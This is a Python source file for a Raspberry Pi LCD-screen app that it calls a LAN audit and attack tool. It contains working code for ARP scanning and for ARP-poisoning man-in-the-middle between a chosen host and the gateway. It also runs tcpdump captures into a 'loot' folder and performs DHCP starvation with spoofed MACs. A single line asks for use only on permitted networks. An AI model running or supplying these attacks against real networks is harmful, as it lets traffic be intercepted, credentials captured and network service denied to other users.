#!/usr/bin/env python3
"""
Ethernet -- LAN audit and attack app for the 128x128 LCD HAT (launcher item).

Tools on the Pi's built-in Ethernet port (eth0):
  LAN Scan      ARP scan of the eth0 subnet, lists live hosts
  ARP MITM      ARP poison between one host and the eth0 gateway,
                with IPv4 forwarding on. Restores ARP and forwarding on stop.
  Packet Sniff  tcpdump capture to a .pcap file in /home/amarpi/ethernet_loot
  DHCP Starve   sends DHCP DISCOVER/REQUEST with random MACs

Only use these tools on networks you own or have permission to test.

Controls:
  UP/DOWN   Move selection
  OK        Select / start
  KEY3      Back / stop / exit to launcher
"""

import os
import random
import re
import signal
import subprocess
import sys
import time

from PIL import Image, ImageDraw, ImageFont

LOOT_DIR = "/home/amarpi/ethernet_loot"
IFACE = "eth0"
IP_CMD = "/usr/sbin/ip" if os.path.exists("/usr/sbin/ip") else "/usr/bin/ip"
TCPDUMP = "/usr/bin/tcpdump"

MITM_SECONDS = 120
SNIFF_SECONDS = 120
STARVE_SECONDS = 60
POISON_INTERVAL = 1.2

W = H = 128
FONT_BOLD = "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf"
FONT_REG = "/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf"

BG = (3, 5, 3)
PANEL = (10, 18, 10)
EDGE = (225, 29, 46)
ACCENT = (57, 255, 20)
ETH = (57, 255, 20)
TEXT = (57, 255, 20)
DIM = (31, 143, 26)
WARN = (255, 90, 102)
BAD = (225, 29, 46)
SEL_BG = (58, 5, 8)
SEL_TEXT = (182, 255, 176)

PINS = {
    "UP": 6, "DOWN": 19, "LEFT": 5, "RIGHT": 26,
    "OK": 13, "KEY1": 21, "KEY2": 20, "KEY3": 16,
}
MENU_ROWS = 4

_fonts = {}


def font(size, bold=True):
    key = (size, bold)
    if key not in _fonts:
        try:
            _fonts[key] = ImageFont.truetype(FONT_BOLD if bold else FONT_REG, size)
        except Exception:
            _fonts[key] = ImageFont.load_default()
    return _fonts[key]


# ------------------------- backend -------------------------

def run(cmd, timeout=10):
    try:
        res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             timeout=timeout, text=True, errors="replace")
        return res.returncode, res.stdout or ""
    except Exception as e:
        return 1, str(e)


def read_text(path, default=""):
    try:
        with open(path, "r") as f:
            return f.read().strip()
    except Exception:
        return default


def iface_details(iface=IFACE):
    """Return link state, MAC, IPv4, prefix and CIDR for one interface."""
    state = read_text("/sys/class/net/%s/operstate" % iface, "missing")
    carrier = read_text("/sys/class/net/%s/carrier" % iface, "")
    mac = read_text("/sys/class/net/%s/address" % iface, "").lower()
    up = state == "up" or carrier == "1"
    ip = None
    prefix = None
    cidr = None
    rc, out = run([IP_CMD, "-4", "-o", "addr", "show", "dev", iface], timeout=5)
    m = re.search(r"inet\s+(\d+\.\d+\.\d+\.\d+)/(\d+)", out)
    if m:
        ip = m.group(1)
        prefix = int(m.group(2))
        try:
            parts = [int(x) for x in ip.split(".")]
            net = ((parts[0] << 24) | (parts[1] << 16) |
                   (parts[2] << 8) | parts[3])
            mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
            base = net & mask
            cidr = "%d.%d.%d.%d/%d" % (
                (base >> 24) & 255, (base >> 16) & 255,
                (base >> 8) & 255, base & 255, prefix)
        except Exception:
            cidr = None
    return {
        "dev": iface, "state": state, "up": up, "mac": mac,
        "ip": ip, "prefix": prefix, "cidr": cidr,
    }


def gateway_for(iface=IFACE):
    """Return the IPv4 default gateway that uses this interface, or None."""
    rc, out = run([IP_CMD, "-4", "route", "show", "default"], timeout=5)
    for line in out.splitlines():
        m = re.search(r"default\s+via\s+(\d+\.\d+\.\d+\.\d+)\s+dev\s+(\S+)", line)
        if m and m.group(2) == iface:
            return m.group(1)
    return None


def ip_key(ip):
    try:
        return tuple(int(x) for x in ip.split("."))
    except Exception:
        return (999, 999, 999, 999)


def _scapy():
    from scapy.all import (ARP, Ether, IP, UDP, BOOTP, DHCP,
                           sendp, srp, srp1, conf)
    conf.verb = 0
    return ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1


def arp_scan(iface, cidr, timeout=1.5, retry=1):
    """ARP scan a subnet. Returns (list of {ip, mac}, error text)."""
    try:
        ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=cidr),
                     iface=iface, timeout=timeout, retry=retry, verbose=0)
    except Exception as e:
        return [], str(e)
    seen = {}
    for _snd, rcv in ans:
        ip = getattr(rcv, "psrc", None)
        mac = (getattr(rcv, "hwsrc", "") or "").lower()
        if ip and mac:
            seen[ip] = mac
    hosts = [{"ip": ip, "mac": mac} for ip, mac in seen.items()]
    hosts.sort(key=lambda h: ip_key(h["ip"]))
    return hosts, ""


def arp_resolve(iface, ip, timeout=1.5, retry=1):
    """Ask the LAN for one IP and return its MAC, or None."""
    try:
        ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                     iface=iface, timeout=timeout, retry=retry, verbose=0)
    except Exception:
        return None
    for _snd, rcv in ans:
        if getattr(rcv, "psrc", None) == ip:
            return (getattr(rcv, "hwsrc", "") or "").lower()
    return None


def save_arp_log(hosts):
    try:
        os.makedirs(LOOT_DIR, exist_ok=True)
        path = os.path.join(LOOT_DIR, "arp_%s.txt" % time.strftime("%H%M%S"))
        with open(path, "w") as f:
            for h in hosts:
                f.write("%s %s\n" % (h["ip"], h["mac"]))
        return path
    except Exception:
        return ""


def random_mac():
    b = [random.randint(0, 255) for _ in range(6)]
    b[0] = (b[0] | 0x02) & 0xFE
    return ":".join("%02x" % x for x in b)


def _chaddr(mac):
    return bytes.fromhex(mac.replace(":", "")) + b"\x00" * 10


def build_dhcp_discover(mac, xid):
    ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
    return (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(op=1, chaddr=_chaddr(mac), xid=xid, flags=0x8000) /
            DHCP(options=[("message-type", "discover"),
                          ("param_req_list", [1, 3, 6, 15, 51, 54]),
                          "end"]))


def build_dhcp_request(mac, xid, ip, server_id):
    ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
    return (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(op=1, chaddr=_chaddr(mac), xid=xid, flags=0x8000) /
            DHCP(options=[("message-type", "request"),
                          ("requested_addr", ip),
                          ("server_id", server_id),
                          ("param_req_list", [1, 3, 6, 15, 51, 54]),
                          "end"]))


def dhcp_option(pkt, key):
    try:
        from scapy.all import DHCP
        for opt in pkt[DHCP].options:
            if isinstance(opt, tuple) and len(opt) >= 2 and opt[0] == key:
                return opt[1]
    except Exception:
        pass
    return None


def _dhcp_exchange(pkt, iface, xid, timeout, stop_check, BOOTP, DHCP, sendp):
    """Send one DHCP packet and wait for a reply with the same xid."""
    from scapy.all import AsyncSniffer
    found = []

    def match(p):
        try:
            return (p.haslayer(BOOTP) and p.haslayer(DHCP) and
                    p[BOOTP].op == 2 and p[BOOTP].xid == xid and
                    dhcp_option(p, "message-type") in (2, 3, 5, 6))
        except Exception:
            return False

    def on_pkt(p):
        if match(p):
            found.append(p)

    sniffer = AsyncSniffer(iface=iface, prn=on_pkt, store=False)
    sniffer.start()
    try:
        time.sleep(0.03)
        sendp(pkt, iface=iface, verbose=0)
        deadline = time.time() + timeout
        while time.time() < deadline and not found:
            if stop_check and stop_check():
                break
            time.sleep(0.02)
    finally:
        try:
            sniffer.stop()
        except Exception:
            pass
    return found[0] if found else None


def dhcp_starve(iface, stop_check=None, tick=None, timeout=STARVE_SECONDS,
                reply_timeout=0.7):
    """Take DHCP leases with random MACs. Returns (sent, leases, error)."""
    try:
        ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
    except Exception as e:
        return 0, 0, "scapy: %s" % e
    t0 = time.time()
    sent = 0
    leases = 0
    err = ""
    while time.time() - t0 < timeout:
        if stop_check and stop_check():
            break
        mac = random_mac()
        xid = random.randint(1, 0xFFFFFFFF)
        sent += 1
        try:
            disc = build_dhcp_discover(mac, xid)
            offer = _dhcp_exchange(disc, iface, xid, reply_timeout,
                                   stop_check, BOOTP, DHCP, sendp)
            if offer is not None and offer.haslayer(BOOTP):
                if offer[BOOTP].xid == xid and offer.haslayer(DHCP):
                    yiaddr = offer[BOOTP].yiaddr
                    sid = dhcp_option(offer, "server_id")
                    if yiaddr and yiaddr != "0.0.0.0" and sid:
                        req = build_dhcp_request(mac, xid, yiaddr, sid)
                        ack = _dhcp_exchange(req, iface, xid, reply_timeout,
                                             stop_check, BOOTP, DHCP, sendp)
                        if ack is not None and ack.haslayer(BOOTP):
                            if ack[BOOTP].xid == xid and ack.haslayer(DHCP):
                                if dhcp_option(ack, "message-type") in (5, "ack"):
                                    leases += 1
        except Exception as e:
            err = str(e)[:80]
            if "Permission" in err or "not permitted" in err:
                break
        if tick:
            tick(sent, leases, time.time() - t0)
    return sent, leases, err


def stop_proc(proc, graceful_sig=signal.SIGTERM, wait=2.0):
    """Stop a child process; try a graceful signal first, then kill."""
    if proc is None:
        return
    try:
        if proc.poll() is None:
            proc.send_signal(graceful_sig)
            try:
                proc.wait(timeout=wait)
            except Exception:
                proc.kill()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    pass
    except Exception:
        pass


class ArpMitm:
    """ARP poison one target and the gateway; restore both on stop()."""

    def __init__(self, iface, target_ip, target_mac, gw_ip, gw_mac, our_mac):
        self.iface = iface
        self.target_ip = target_ip
        self.target_mac = target_mac.lower()
        self.gw_ip = gw_ip
        self.gw_mac = gw_mac.lower()
        self.our_mac = our_mac.lower()
        self._ipfwd_orig = None
        self._poisoned = False

    def _arp_reply(self, eth_src, eth_dst, arp_src_ip, arp_dst_ip, arp_dst_mac):
        ARP, Ether, IP, UDP, BOOTP, DHCP, sendp, srp, srp1 = _scapy()
        pkt = (Ether(src=eth_src, dst=eth_dst) /
               ARP(op=2, hwsrc=eth_src, psrc=arp_src_ip,
                   hwdst=arp_dst_mac, pdst=arp_dst_ip))
        sendp(pkt, iface=self.iface, verbose=0)

    def _write_ipfwd(self, value):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write(str(value) + "\n")
            return ""
        except Exception as e:
            return str(e)

    def _restore_ipfwd(self):
        if self._ipfwd_orig is None:
            return ""
        cur = read_text("/proc/sys/net/ipv4/ip_forward", "")
        err = ""
        if cur != self._ipfwd_orig:
            err = self._write_ipfwd(self._ipfwd_orig)
        self._ipfwd_orig = None
        return err

    def start(self):
        cur = read_text("/proc/sys/net/ipv4/ip_forward", "")
        if cur == "":
            return "cannot read ip_forward"
        self._ipfwd_orig = cur
        if cur != "1":
            err = self._write_ipfwd("1")
            if err:
                self._ipfwd_orig = None
                return "ip_forward: %s" % err[:40]
        self._poisoned = True
        try:
            self.poison()
        except Exception as e:
            self.stop()
            return "poison: %s" % str(e)[:40]
        return ""

    def poison(self):
        # Tell the target: gateway IP is at our MAC.
        self._arp_reply(self.our_mac, self.target_mac,
                        self.gw_ip, self.target_ip, self.target_mac)
        # Tell the gateway: target IP is at our MAC.
        self._arp_reply(self.our_mac, self.gw_mac,
                        self.target_ip, self.gw_ip, self.gw_mac)

    def stop(self):
        notes = []
        if self._poisoned:
            try:
                for _ in range(5):
                    # Tell the target the real gateway MAC.
                    self._arp_reply(self.gw_mac, self.target_mac,
                                    self.gw_ip, self.target_ip, self.target_mac)
                    # Tell the gateway the real target MAC.
                    self._arp_reply(self.target_mac, self.gw_mac,
                                    self.target_ip, self.gw_ip, self.gw_mac)
                    time.sleep(0.12)
            except Exception as e:
                notes.append("arp: %s" % str(e)[:30])
            self._poisoned = False
        err = self._restore_ipfwd()
        if err:
            notes.append("ip_forward: %s" % err[:30])
        return "; ".join(notes)


# ------------------------- LCD drawing -------------------------

def base_img(title, accent=ETH):
    img = Image.new("RGB", (W, H), BG)
    d = ImageDraw.Draw(img)
    d.rectangle([0, 0, W - 1, H - 1], outline=EDGE)
    d.text((W // 2, 10), title, font=font(10), fill=accent, anchor="mm")
    d.line([(8, 19), (W - 9, 19)], fill=EDGE)
    return img, d


def draw_list(title, items, sel, footer, accent=ETH):
    img, d = base_img(title, accent)
    n = len(items)
    rows = min(MENU_ROWS, n) if n else 0
    top = 0
    if sel >= rows and rows:
        top = sel - rows + 1
    if top > n - rows:
        top = max(0, n - rows)
    y0 = 23
    row_h = 22
    for r in range(rows):
        i = top + r
        y = y0 + r * (row_h + 2)
        box = [4, y, W - 5, y + row_h - 1]
        mid = y + row_h // 2
        label = str(items[i])[:18]
        if i == sel:
            d.rounded_rectangle(box, radius=5, fill=SEL_BG, outline=EDGE)
            d.text((W // 2, mid), label, font=font(9), fill=SEL_TEXT, anchor="mm")
        else:
            d.rounded_rectangle(box, radius=5, fill=PANEL, outline=EDGE)
            d.text((W // 2, mid), label, font=font(9), fill=TEXT, anchor="mm")
    if not n:
        d.text((W // 2, 64), "Nothing found", font=font(9), fill=WARN, anchor="mm")
    d.text((W // 2, 121), footer[:22], font=font(7, bold=False), fill=DIM, anchor="mm")
    return img


def draw_target(target, gw_ip, sel):
    img, d = base_img("TARGET", ETH)
    d.text((7, 25), "IP  %s" % target["ip"], font=font(9, bold=False), fill=TEXT)
    d.text((7, 38), "MAC %s" % target["mac"], font=font(8, bold=False), fill=DIM)
    d.text((7, 51), "GW  %s" % (gw_ip or "not found"),
           font=font(9, bold=False), fill=TEXT if gw_ip else WARN)
    acts = ["ARP MITM", "Back"]
    for idx, label in enumerate(acts):
        y = 68 + idx * 25
        box = [4, y, W - 5, y + 21]
        mid = y + 10
        if idx == sel:
            d.rounded_rectangle(box, radius=5, fill=SEL_BG, outline=EDGE)
            d.text((W // 2, mid), label, font=font(10), fill=SEL_TEXT, anchor="mm")
        else:
            d.rounded_rectangle(box, radius=5, fill=PANEL, outline=EDGE)
            d.text((W // 2, mid), label, font=font(10), fill=TEXT, anchor="mm")
    d.text((W // 2, 121), "UP/DN OK  K3=back", font=font(7, bold=False),
           fill=DIM, anchor="mm")
    return img


def draw_msg(title, lines, color=WARN):
    img, d = base_img(title, color)
    y = 31
    for text in lines[:6]:
        d.text((W // 2, y), str(text)[:22], font=font(8, bold=False),
               fill=TEXT, anchor="mm")
        y += 13
    return img


def draw_busy(title, line1, line2, color=WARN):
    img, d = base_img(title, color)
    d.text((W // 2, 40), str(line1)[:20], font=font(9), fill=TEXT, anchor="mm")
    d.text((W // 2, 60), str(line2)[:20], font=font(8, bold=False),
           fill=DIM, anchor="mm")
    d.text((W // 2, 112), "please wait", font=font(7, bold=False),
           fill=DIM, anchor="mm")
    return img


def draw_progress(title, line1, line2, elapsed, total, color=ETH):
    img, d = base_img(title, color)
    d.text((W // 2, 34), str(line1)[:20], font=font(9), fill=TEXT, anchor="mm")
    d.text((W // 2, 52), str(line2)[:20], font=font(8, bold=False),
           fill=DIM, anchor="mm")
    x0, x1, y0, y1 = 12, W - 13, 68, 80
    d.rectangle([x0, y0, x1, y1], outline=EDGE)
    frac = 0.0 if not total else max(0.0, min(1.0, elapsed / float(total)))
    if frac > 0:
        d.rectangle([x0 + 1, y0 + 1, x0 + int((x1 - x0 - 1) * frac), y1 - 1],
                    fill=color)
    d.text((W // 2, 94), "%ds / %ds" % (int(elapsed), int(total)),
           font=font(8, bold=False), fill=TEXT, anchor="mm")
    d.text((W // 2, 116), "KEY3 = stop", font=font(7, bold=False),
           fill=DIM, anchor="mm")
    return img


def preview(out_dir):
    os.makedirs(out_dir, exist_ok=True)
    sample_hosts = [
        {"ip": "192.168.0.1", "mac": "aa:bb:cc:00:00:01"},
        {"ip": "192.168.0.20", "mac": "dc:a6:32:11:22:33"},
        {"ip": "192.168.0.31", "mac": "b8:27:eb:44:55:66"},
        {"ip": "192.168.0.42", "mac": "00:1a:2b:3c:4d:5e"},
        {"ip": "192.168.0.55", "mac": "02:42:ac:11:00:02"},
    ]
    frames = [
        draw_list("ETHERNET", ["LAN Scan", "ARP MITM", "Packet Sniff",
                               "DHCP Starve", "Exit"], 0,
                  "eth0 192.168.0.10", ETH),
        draw_list("HOSTS 5", [h["ip"] for h in sample_hosts], 1,
                  "OK=MITM K3=menu", ETH),
        draw_target(sample_hosts[1], "192.168.0.1", 0),
        draw_progress("ARP MITM", "192.168.0.20", "gw 192.168.0.1", 4, MITM_SECONDS),
        draw_msg("ARP RESTORED", ["Target 192.168.0.20",
                                  "Gateway 192.168.0.1",
                                  "ARP cache restored", "KEY3 = back"], ACCENT),
        draw_progress("SNIFF", "sniff_215959.pcap", "24 KB captured", 10,
                      SNIFF_SECONDS),
        draw_progress("DHCP STARVE", "sent 12", "leases 3", 14, STARVE_SECONDS),
        draw_msg("STARVE DONE", ["sent 24 DISCOVER", "leases taken 5",
                                 "KEY3 = back"], ACCENT),
    ]
    gap = 4
    sheet = Image.new("RGB", (len(frames) * W + (len(frames) - 1) * gap, H),
                      (80, 80, 80))
    for i, f in enumerate(frames):
        sheet.paste(f, (i * (W + gap), 0))
    path = os.path.join(out_dir, "ethernet_preview.png")
    sheet.save(path)
    print("preview saved:", path, flush=True)


def return_to_launcher():
    try:
        subprocess.Popen(
            ["/usr/bin/systemd-run", "--quiet", "--collect", "--on-active=1",
             "/usr/bin/systemctl", "start", "lcd-launcher.service"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except Exception as e:
        print("launcher reschedule failed: %s" % e, flush=True)


def _term(signum, frame):
    raise KeyboardInterrupt()


# ------------------------- app -------------------------

def main():
    signal.signal(signal.SIGTERM, _term)
    import RPi.GPIO as GPIO
    import LCD_1in44

    GPIO.setmode(GPIO.BCM)
    GPIO.setwarnings(False)
    for pin in PINS.values():
        GPIO.setup(pin, GPIO.IN, pull_up_down=GPIO.PUD_UP)

    lcd = LCD_1in44.LCD()
    lcd.LCD_Init(LCD_1in44.SCAN_DIR_DFT)
    lcd.LCD_Clear()

    last_btn_name = None
    last_btn_time = 0.0

    def read_btn():
        nonlocal last_btn_name, last_btn_time
        for name, pin in PINS.items():
            if GPIO.input(pin) == 0:
                now = time.time()
                if name == last_btn_name and (now - last_btn_time) < 0.15:
                    return None
                last_btn_time = now
                last_btn_name = name
                return name
        last_btn_name = None
        return None

    def key3_down():
        return GPIO.input(PINS["KEY3"]) == 0

    def show(img):
        lcd.LCD_ShowImage(img, 0, 0)

    def wait_back():
        while key3_down():
            time.sleep(0.05)
        time.sleep(0.12)
        while read_btn() != "KEY3":
            time.sleep(0.04)

    def show_back(title, lines, color=WARN):
        show(draw_msg(title, lines, color))
        wait_back()

    print("ethernet_ui start", flush=True)
    main_items = ["LAN Scan", "ARP MITM", "Packet Sniff",
                  "DHCP Starve", "Exit"]
    main_sel = 0
    hosts = []
    host_sel = 0
    act_sel = 0
    scan_purpose = "scan"
    state = "menu"
    dirty = True
    mitm = None
    sniff_proc = None

    try:
        while True:
            if state == "menu":
                if dirty:
                    info = iface_details(IFACE)
                    if info["up"]:
                        if info["ip"]:
                            footer = "%s %s" % (IFACE, info["ip"])
                        else:
                            footer = "%s UP no IPv4" % IFACE
                        color = ACCENT
                    else:
                        footer = "%s DOWN - no link" % IFACE
                        color = WARN
                    show(draw_list("ETHERNET", main_items, main_sel,
                                   footer, color))
                    dirty = False
                b = read_btn()
                if b == "KEY3":
                    break
                if b == "UP":
                    main_sel = (main_sel - 1) % len(main_items)
                    dirty = True
                elif b == "DOWN":
                    main_sel = (main_sel + 1) % len(main_items)
                    dirty = True
                elif b == "OK":
                    if main_sel == 4:
                        break
                    info = iface_details(IFACE)
                    if not info["up"]:
                        show_back("NO ETHERNET", [
                            "%s is DOWN" % IFACE,
                            "Connect an Ethernet",
                            "cable and retry",
                            "KEY3 = back",
                        ])
                        dirty = True
                        continue
                    if main_sel in (0, 1):
                        if not info["cidr"]:
                            show_back("NO IPV4", [
                                "%s has no address" % IFACE,
                                "Wait for DHCP or set IP",
                                "KEY3 = back",
                            ])
                            dirty = True
                            continue
                        scan_purpose = "mitm" if main_sel == 1 else "scan"
                        state = "scan"
                        dirty = True
                    elif main_sel == 2:
                        state = "sniff"
                        dirty = True
                    elif main_sel == 3:
                        state = "starve"
                        dirty = True
                time.sleep(0.04)

            elif state == "scan":
                info = iface_details(IFACE)
                if not info["up"] or not info["cidr"]:
                    show_back("NO ETHERNET", [
                        "%s link/IP missing" % IFACE,
                        "KEY3 = back",
                    ])
                    state = "menu"
                    dirty = True
                    continue
                show(draw_busy("LAN SCAN", info["cidr"], "ARP requests..."))
                found, err = arp_scan(IFACE, info["cidr"])
                if err and not found:
                    show_back("SCAN ERROR", [err[:22], "KEY3 = back"])
                    state = "menu"
                    dirty = True
                    continue
                if scan_purpose == "mitm":
                    gw_ip = gateway_for(IFACE)
                    found = [h for h in found
                             if h["ip"] != info["ip"] and h["ip"] != gw_ip]
                hosts = found
                if hosts:
                    save_arp_log(hosts)
                host_sel = 0
                state = "hosts"
                dirty = True

            elif state == "hosts":
                if dirty:
                    show(draw_list("HOSTS %d" % len(hosts),
                                   [h["ip"] for h in hosts], host_sel,
                                   "OK=MITM K3=menu", ETH))
                    dirty = False
                b = read_btn()
                if b == "KEY3":
                    state = "menu"
                    dirty = True
                elif b == "UP" and hosts:
                    host_sel = (host_sel - 1) % len(hosts)
                    dirty = True
                elif b == "DOWN" and hosts:
                    host_sel = (host_sel + 1) % len(hosts)
                    dirty = True
                elif b == "OK" and hosts:
                    act_sel = 0
                    state = "actions"
                    dirty = True
                time.sleep(0.04)

            elif state == "actions":
                target = hosts[host_sel]
                gw_ip = gateway_for(IFACE)
                if dirty:
                    show(draw_target(target, gw_ip, act_sel))
                    dirty = False
                b = read_btn()
                if b == "KEY3":
                    state = "hosts"
                    dirty = True
                elif b == "UP":
                    act_sel = (act_sel - 1) % 2
                    dirty = True
                elif b == "DOWN":
                    act_sel = (act_sel + 1) % 2
                    dirty = True
                elif b == "OK":
                    if act_sel == 1:
                        state = "hosts"
                        dirty = True
                    else:
                        info = iface_details(IFACE)
                        if not info["up"] or not info["ip"] or not info["mac"]:
                            show_back("NO ETHERNET", [
                                "%s link/IP missing" % IFACE,
                                "KEY3 = back",
                            ])
                            dirty = True
                            continue
                        if not gw_ip:
                            show_back("NO GATEWAY", [
                                "No default route on %s" % IFACE,
                                "KEY3 = back",
                            ])
                            dirty = True
                            continue
                        if target["ip"] == gw_ip or target["ip"] == info["ip"]:
                            show_back("BAD TARGET", [
                                "Gateway/Pi is not a target",
                                "KEY3 = back",
                            ])
                            dirty = True
                            continue
                        gw_mac = None
                        for h in hosts:
                            if h["ip"] == gw_ip:
                                gw_mac = h["mac"]
                                break
                        if not gw_mac:
                            show(draw_busy("ARP", "Finding gateway", gw_ip))
                            gw_mac = arp_resolve(IFACE, gw_ip)
                        if not gw_mac:
                            show_back("NO GATEWAY MAC", [
                                "Gateway did not answer ARP",
                                "KEY3 = back",
                            ])
                            dirty = True
                            continue
                        mitm = ArpMitm(IFACE, target["ip"], target["mac"],
                                       gw_ip, gw_mac, info["mac"])
                        err = mitm.start()
                        if err:
                            mitm = None
                            show_back("MITM ERROR", [err[:22], "KEY3 = back"])
                            dirty = True
                            continue
                        print("mitm start target=%s gw=%s" % (
                            target["ip"], gw_ip), flush=True)
                        state = "mitm"
                        dirty = True
                time.sleep(0.04)

            elif state == "mitm":
                target = hosts[host_sel]
                t0 = time.time()
                next_poison = t0 + POISON_INTERVAL
                last_draw = 0.0
                err = ""
                elapsed = 0.0
                while True:
                    now = time.time()
                    elapsed = now - t0
                    if elapsed >= MITM_SECONDS:
                        break
                    if now >= next_poison:
                        try:
                            mitm.poison()
                        except Exception as e:
                            err = str(e)
                            break
                        next_poison = now + POISON_INTERVAL
                    if now - last_draw >= 0.5:
                        show(draw_progress("ARP MITM", target["ip"],
                                           "gw %s" % mitm.gw_ip,
                                           elapsed, MITM_SECONDS))
                        last_draw = now
                    b = read_btn()
                    if b == "KEY3":
                        break
                    time.sleep(0.08)
                note = mitm.stop()
                mitm = None
                print("mitm stop target=%s note=%s err=%s" % (
                    target["ip"], note or "ok", err or "none"), flush=True)
                if err:
                    show_back("MITM ERROR", [
                        err[:22], "ARP restored",
                        "KEY3 = back",
                    ])
                elif note:
                    show_back("MITM STOPPED", [
                        "ARP restore note:",
                        note[:22], "KEY3 = back",
                    ])
                else:
                    show_back("ARP RESTORED", [
                        "Target %s" % target["ip"],
                        "Gateway restored",
                        "Ran %ds" % int(elapsed),
                        "KEY3 = back",
                    ], ACCENT)
                state = "menu"
                dirty = True

            elif state == "sniff":
                try:
                    os.makedirs(LOOT_DIR, exist_ok=True)
                    path = os.path.join(LOOT_DIR, "sniff_%s.pcap" %
                                        time.strftime("%H%M%S"))
                    sniff_proc = subprocess.Popen(
                        [TCPDUMP, "-i", IFACE, "-nn", "-U", "-s", "0",
                         "-w", path],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                except Exception as e:
                    show_back("SNIFF ERROR", [str(e)[:22], "KEY3 = back"])
                    state = "menu"
                    dirty = True
                    continue
                show(draw_progress("SNIFF", "starting tcpdump", IFACE, 0,
                                   SNIFF_SECONDS))
                time.sleep(0.3)
                if sniff_proc.poll() is not None:
                    stop_proc(sniff_proc)
                    sniff_proc = None
                    show_back("SNIFF ERROR", [
                        "tcpdump did not start",
                        "Check eth0 and root",
                        "KEY3 = back",
                    ])
                    state = "menu"
                    dirty = True
                    continue
                t0 = time.time()
                last_draw = 0.0
                elapsed = 0.0
                while True:
                    now = time.time()
                    elapsed = now - t0
                    if now - last_draw >= 0.5:
                        try:
                            kb = os.path.getsize(path) // 1024
                        except Exception:
                            kb = 0
                        show(draw_progress("SNIFF",
                                           os.path.basename(path),
                                           "%d KB captured" % kb,
                                           elapsed, SNIFF_SECONDS))
                        last_draw = now
                    b = read_btn()
                    if b == "KEY3" or elapsed >= SNIFF_SECONDS:
                        break
                    if sniff_proc.poll() is not None:
                        break
                    time.sleep(0.05)
                stop_proc(sniff_proc, graceful_sig=signal.SIGINT)
                sniff_proc = None
                try:
                    size = os.path.getsize(path)
                except Exception:
                    size = 0
                print("sniff stop file=%s bytes=%d" % (path, size), flush=True)
                if size <= 0:
                    show_back("NO CAPTURE", [
                        "0 packets saved",
                        "KEY3 = back",
                    ])
                else:
                    show_back("CAPTURE SAVED", [
                        os.path.basename(path)[:22],
                        "%d KB in %ds" % (size // 1024, int(elapsed)),
                        "in ethernet_loot",
                        "KEY3 = back",
                    ], ACCENT)
                state = "menu"
                dirty = True

            elif state == "starve":
                t0 = time.time()
                last_draw = [0.0]

                def tick(sent, leases, elapsed):
                    now = time.time()
                    if now - last_draw[0] >= 0.4:
                        last_draw[0] = now
                        show(draw_progress("DHCP STARVE",
                                           "sent %d" % sent,
                                           "leases %d" % leases,
                                           elapsed, STARVE_SECONDS))

                show(draw_progress("DHCP STARVE", "starting...", IFACE, 0,
                                   STARVE_SECONDS))
                sent, leases, err = dhcp_starve(
                    IFACE, stop_check=key3_down, tick=tick,
                    timeout=STARVE_SECONDS)
                while key3_down():
                    time.sleep(0.05)
                elapsed = time.time() - t0
                print("starve stop sent=%d leases=%d err=%s" % (
                    sent, leases, err or "none"), flush=True)
                if err:
                    show_back("STARVE STOPPED", [
                        "sent %d" % sent,
                        "leases %d" % leases,
                        err[:22], "KEY3 = back",
                    ])
                else:
                    show_back("STARVE DONE", [
                        "sent %d DISCOVER" % sent,
                        "leases taken %d" % leases,
                        "time %ds" % int(elapsed),
                        "KEY3 = back",
                    ], ACCENT if leases else WARN)
                state = "menu"
                dirty = True

    finally:
        if mitm is not None:
            try:
                note = mitm.stop()
                print("mitm finally restore: %s" % (note or "ok"), flush=True)
            except Exception as e:
                print("mitm finally restore error: %s" % e, flush=True)
        stop_proc(sniff_proc, graceful_sig=signal.SIGINT)
        try:
            lcd.LCD_Init(LCD_1in44.SCAN_DIR_DFT)
            lcd.LCD_Clear()
        except Exception:
            pass
        try:
            GPIO.cleanup()
        except Exception:
            pass
        print("ethernet_ui exited", flush=True)
    return 0


if __name__ == "__main__":
    if len(sys.argv) >= 3 and sys.argv[1] == "--preview":
        preview(sys.argv[2])
        sys.exit(0)
    rc = 1
    try:
        rc = main()
    except KeyboardInterrupt:
        rc = 0
    finally:
        return_to_launcher()
    sys.exit(rc)
